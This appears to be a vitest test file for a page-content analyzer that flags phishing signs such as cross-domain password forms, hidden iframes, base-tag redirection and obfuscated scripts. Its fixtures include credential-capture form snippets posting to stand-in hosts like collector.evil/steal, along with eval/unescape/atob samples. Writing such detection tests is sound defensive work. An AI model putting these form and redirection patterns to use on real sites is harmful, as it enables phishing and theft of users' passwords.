import { describe, expect, it } from "vitest";

import { analyzePageContent } from "@/lib/domain/content-analysis";
import { pageContentFindingsSchema } from "@/lib/domain/schemas";

const FINAL_URL = "https://landing.example/login";

describe("analyzePageContent", () => {
  it("extracts the title and collapses whitespace", () => {
    const findings = analyzePageContent(
      "<html><head><title>\n  Secure   Login\n</title></head></html>",
      FINAL_URL,
    );

    expect(findings.title).toBe("Secure Login");
  });

  it("counts a cut-off field without treating it as a complete form control", () => {
    const clipped = analyzePageContent(
      '<form action="https://other.test"><input type=password',
      FINAL_URL,
    );
    expect(clipped.passwordInputCount).toBe(1);
    expect(clipped.crossOriginPasswordFormHosts).toEqual([]);

    const frame = analyzePageContent('<iframe style="display:none"', FINAL_URL);
    expect(frame.iframeCount).toBe(1);
    expect(frame.hiddenIframeCount).toBe(0);
  });

  it("uses the first title and the first refresh tag even with an incomplete capture", () => {
    const findings = analyzePageContent(
      '<title lang="en">First</TITLE><title>Next</title>' +
        '<meta charset="UTF-8"><meta http-equiv="Refresh" content="0; url=/first">' +
        '<meta http-equiv="refresh" content="0; url=/next"><title>Partial',
      FINAL_URL,
    );
    expect(findings.title).toBe("First");
    expect(findings.metaRefreshTarget).toBe(new URL("/first", FINAL_URL).href);
    expect(analyzePageContent("<title>No end", FINAL_URL).title).toBeNull();
  });

  it("flags forms posting to a different registrable domain", () => {
    const html = `
      <form action="https://collector.evil/steal" method="post"></form>
      <form action="/local-login" method="post"></form>
      <form action="https://sub.landing.example/ok"></form>
      <form method="post"></form>
    `;

    const findings = analyzePageContent(html, FINAL_URL);

    expect(findings.crossOriginFormHosts).toEqual(["collector.evil"]);
    expect(findings.crossOriginPasswordFormHosts).toEqual([]);
  });

  it("does not associate a local password input with an unrelated cross-origin form", () => {
    const findings = analyzePageContent(
      `
        <form action="/login"><input type="password"></form>
        <form action="https://newsletter.other/subscribe"><input type="email"></form>
      `,
      FINAL_URL,
    );

    expect(findings.passwordInputCount).toBe(1);
    expect(findings.crossOriginFormHosts).toEqual(["newsletter.other"]);
    expect(findings.crossOriginPasswordFormHosts).toEqual([]);
  });

  it("checks ownership separately when forms share a destination", () => {
    const findings = analyzePageContent(
      '<form id="first" action="https://shop.other/order"></form>' +
        '<form id="second"><input type="password"></form>' +
        '<button form="second" formaction="https://shop.other/order">Buy</button>' +
        '<button form="first" formaction="https://mail.other/signup">Subscribe</button>',
      FINAL_URL,
    );
    expect(findings.crossOriginFormHosts).toEqual(["shop.other", "mail.other"]);
    expect(findings.crossOriginPasswordFormHosts).toEqual(["shop.other"]);
  });

  it("keeps the first closing boundary of each form in a partial page", () => {
    const findings = analyzePageContent(
      '<form action="https://first.other"><form action="https://second.other">' +
        '<input type=password></FORM ><form action="https://third.other">' +
        '<button formaction="https://fourth.other">Continue</button>',
      FINAL_URL,
    );
    expect(findings.crossOriginFormHosts).toEqual([
      "first.other",
      "second.other",
      "third.other",
      "fourth.other",
    ]);
    expect(findings.crossOriginPasswordFormHosts).toEqual([
      "first.other",
      "second.other",
    ]);
  });

  it("honors explicit password-input form ownership", () => {
    const findings = analyzePageContent(
      `
        <form id="remote" action="https://collector.evil/submit"></form>
        <input type="password" form="remote">
        <form action="https://decoy.evil/submit">
          <input type="password" form="local">
        </form>
        <form id="local" action="/login"></form>
      `,
      FINAL_URL,
    );

    expect(findings.crossOriginFormHosts).toEqual([
      "collector.evil",
      "decoy.evil",
    ]);
    expect(findings.crossOriginPasswordFormHosts).toEqual(["collector.evil"]);
  });

  it("tracks contained submit-control action overrides", () => {
    const findings = analyzePageContent(
      `
        <form action="">
          <input type="password">
          <button formaction="https://button.evil/capture">Continue</button>
          <input type="submit" formaction="https://input.evil/capture">
          <input type="image" formaction="/same-origin">
        </form>
      `,
      FINAL_URL,
    );

    expect(findings.crossOriginFormHosts).toEqual([
      "button.evil",
      "input.evil",
    ]);
    expect(findings.crossOriginPasswordFormHosts).toEqual([
      "button.evil",
      "input.evil",
    ]);
  });

  it("tracks base-relative overrides on external submit controls", () => {
    const findings = analyzePageContent(
      `
        <base href="https://base.evil/capture/">
        <form id="login" action="https://landing.example/login">
          <input type="password">
        </form>
        <input type="image" form="login" formaction="collect">
      `,
      FINAL_URL,
    );

    expect(findings.crossOriginFormHosts).toEqual(["base.evil"]);
    expect(findings.crossOriginPasswordFormHosts).toEqual(["base.evil"]);
  });

  it("ignores non-submit overrides and keeps unrelated forms separate", () => {
    const findings = analyzePageContent(
      `
        <form id="login" action="/login">
          <input type="password">
          <button type="button" formaction="https://button.evil/capture">Preview</button>
          <input type="button" formaction="https://input.evil/capture">
          <input type="reset" formaction="https://reset.evil/capture">
          <input formaction="https://text.evil/capture">
          <button disabled formaction="https://disabled.evil/capture">Disabled</button>
          <button data-formaction="https://data.evil/capture">Local submit</button>
        </form>
        <form id="newsletter" action="/subscribe"></form>
        <button form="newsletter" formaction="https://newsletter.evil/subscribe">Subscribe</button>
      `,
      FINAL_URL,
    );

    expect(findings.crossOriginFormHosts).toEqual(["newsletter.evil"]);
    expect(findings.crossOriginPasswordFormHosts).toEqual([]);
  });

  it("resolves relative form actions against a cross-origin document base", () => {
    const findings = analyzePageContent(
      `<base href=https://evil.example/><form action=/collect><input type=password>`,
      FINAL_URL,
    );

    expect(findings.crossOriginFormHosts).toEqual(["evil.example"]);
    expect(findings.crossOriginPasswordFormHosts).toEqual(["evil.example"]);
    expect(findings.passwordInputCount).toBe(1);
  });

  it("keeps relative form actions local with a same-origin document base", () => {
    const findings = analyzePageContent(
      `<base href="/account/"><form action="collect"></form>`,
      FINAL_URL,
    );

    expect(findings.crossOriginFormHosts).toEqual([]);
  });

  it("resolves a relative meta refresh against a cross-origin document base", () => {
    const findings = analyzePageContent(
      `<base href="https://evil.example/capture/"><form action="collect"></form><meta http-equiv="refresh" content="0; url=next">`,
      FINAL_URL,
    );

    expect(findings.crossOriginFormHosts).toEqual(["evil.example"]);
    expect(findings.metaRefreshTarget).toBe(
      "https://evil.example/capture/next",
    );
  });

  it("resolves a relative meta refresh against a same-origin document base", () => {
    const findings = analyzePageContent(
      `<base href="/account/"><form action="collect"></form><meta http-equiv="refresh" content="0; url=next">`,
      FINAL_URL,
    );

    expect(findings.crossOriginFormHosts).toEqual([]);
    expect(findings.metaRefreshTarget).toBe(
      "https://landing.example/account/next",
    );
  });

  it("preserves absolute meta refresh targets under a cross-origin base", () => {
    const findings = analyzePageContent(
      `<base href="https://evil.example/capture/"><form action="collect"></form><meta http-equiv="refresh" content="0; url=https://next.example/page">`,
      FINAL_URL,
    );

    expect(findings.crossOriginFormHosts).toEqual(["evil.example"]);
    expect(findings.metaRefreshTarget).toBe("https://next.example/page");
  });

  it("uses only the first base with an href, falling back when it is invalid", () => {
    const firstBaseWins = analyzePageContent(
      `<base target="_blank"><base href="/account/"><base href="https://evil.example/"><form action="collect"></form>`,
      FINAL_URL,
    );
    expect(firstBaseWins.crossOriginFormHosts).toEqual([]);

    const invalidFirstBase = analyzePageContent(
      `<base href="http://["><base href="https://evil.example/"><form action="/collect"></form>`,
      FINAL_URL,
    );
    expect(invalidFirstBase.crossOriginFormHosts).toEqual([]);

    const blockedFirstBase = analyzePageContent(
      `<base href="javascript:void(0)"><base href="https://evil.example/"><form action="/collect"></form>`,
      FINAL_URL,
    );
    expect(blockedFirstBase.crossOriginFormHosts).toEqual([]);
  });

  it("counts password inputs and iframes, including hidden ones", () => {
    const html = `
      <input type="password" name="pw">
      <input type='password'>
      <input type=text>
      <iframe src="https://a.example"></iframe>
      <iframe src="https://b.example" style="display:none"></iframe>
      <iframe width="0" height="0" src="https://c.example"></iframe>
    `;

    const findings = analyzePageContent(html, FINAL_URL);

    expect(findings.passwordInputCount).toBe(2);
    expect(findings.iframeCount).toBe(3);
    expect(findings.hiddenIframeCount).toBe(2);
  });

  it("collects obfuscation hints without duplicates", () => {
    const blob = "A".repeat(600);
    const html = `
      <script>
        eval(unescape("%61"));
        var payload = atob("${blob}");
        document.write(unescape(x));
      </script>
    `;

    const findings = analyzePageContent(html, FINAL_URL);

    expect(findings.obfuscationHints).toContain("eval() call");
    expect(findings.obfuscationHints).toContain("unescape() call");
    expect(findings.obfuscationHints).toContain("atob() base64 decoding");
    expect(findings.obfuscationHints).toContain("very long base64-like blob");
  });

  it("resolves meta-refresh targets and rejects non-web schemes", () => {
    const redirecting = analyzePageContent(
      `<meta http-equiv="refresh" content="0; url=https://next.example/page">`,
      FINAL_URL,
    );
    expect(redirecting.metaRefreshTarget).toBe("https://next.example/page");

    const relative = analyzePageContent(
      `<meta http-equiv=refresh content="2;url=/next">`,
      FINAL_URL,
    );
    expect(relative.metaRefreshTarget).toBe("https://landing.example/next");

    const dataScheme = analyzePageContent(
      `<meta http-equiv="refresh" content="0; url=data:text/html,x">`,
      FINAL_URL,
    );
    expect(dataScheme.metaRefreshTarget).toBeNull();
  });

  it("returns empty findings for benign minimal pages", () => {
    const findings = analyzePageContent(
      "<html><body><p>hello</p></body></html>",
      FINAL_URL,
    );

    expect(findings).toEqual({
      title: null,
      crossOriginFormHosts: [],
      crossOriginPasswordFormHosts: [],
      passwordInputCount: 0,
      iframeCount: 0,
      hiddenIframeCount: 0,
      obfuscationHints: [],
      metaRefreshTarget: null,
    });
  });

  it("keeps content findings from before form association parseable", () => {
    const findings = pageContentFindingsSchema.parse({
      title: "Login",
      crossOriginFormHosts: ["collector.evil"],
      passwordInputCount: 1,
      iframeCount: 0,
      hiddenIframeCount: 0,
      obfuscationHints: [],
      metaRefreshTarget: null,
    });

    expect(findings.crossOriginPasswordFormHosts).toBeUndefined();
  });
});
